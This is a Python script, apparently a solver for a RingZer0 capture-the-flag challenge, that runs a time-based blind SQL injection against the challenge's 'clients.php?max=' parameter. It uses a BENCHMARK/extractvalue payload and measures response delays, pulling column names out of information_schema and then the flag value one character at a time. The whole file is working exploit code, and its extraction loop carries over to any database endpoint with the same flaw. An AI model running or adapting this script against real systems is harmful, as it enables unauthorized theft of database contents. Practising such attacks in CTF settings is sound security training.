#!/usr/bin/env python3
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
BENCH = 12000000
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = f",BENCHMARK({BENCH},SHA1(1)),1))))),1)"


class Oracle:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = "codex-ctf-prefix-extract"
        self.threshold = 3.0

    def once(self, cond):
        url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
        start = time.time()
        try:
            self.s.get(url, timeout=35)
            return time.time() - start
        except requests.RequestException as exc:
            print(f"[!] request error {exc}")
            time.sleep(1)
            return None

    def check(self, cond):
        t1 = self.once(cond)
        if t1 is None:
            t1 = self.once(cond)
        if t1 is None:
            return False
        if t1 <= self.threshold:
            print(f"[F] {cond} -> {t1:.2f}")
            return False
        t2 = self.once(cond)
        ok = t2 is not None and t2 > self.threshold
        print(f"[{'T' if ok else 'f?'}] {cond} -> {t1:.2f}, {t2 if t2 is not None else None}")
        return ok


def hx(s):
    return "0x" + s.encode().hex()


def extract(o, expr, alphabet, max_len):
    out = ""
    for pos in range(1, max_len + 1):
        if o.check(f"LENGTH(({expr}))<{pos}"):
            return out
        for ch in alphabet:
            cond = f"SUBSTR(({expr}),{pos},1)={hx(ch)}"
            if o.check(cond):
                out += ch
                print(f"[+] pos={pos} ch={ch!r} out={out!r}", flush=True)
                break
        else:
            raise RuntimeError(f"missed char {pos}; out={out!r}")
    return out


def main():
    o = Oracle()
    print("sanity true", o.check("1=1"))
    print("sanity false", o.check("1=2"))
    col_expr = "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema=database() AND table_name=0x666c6167"
    col_alphabet = string.ascii_lowercase + string.digits + "_,"
    cols = extract(o, col_expr, col_alphabet, 80)
    print(f"[+] COLS={cols}")
    for col in cols.split(","):
        if not col:
            continue
        val_expr = f"SELECT `{col}` FROM `flag` LIMIT 0,1"
        if not o.check(f"LENGTH(({val_expr}))>0"):
            continue
        value_alphabet = "FLAG-" + string.ascii_letters + string.digits + "{}_@$.:/,-"
        seen = set()
        value_alphabet = "".join(c for c in value_alphabet if not (c in seen or seen.add(c)))
        value = extract(o, val_expr, value_alphabet, 96)
        print(f"[+] VALUE {col}={value}")
        if value.startswith("FLAG-"):
            return


if __name__ == "__main__":
    main()
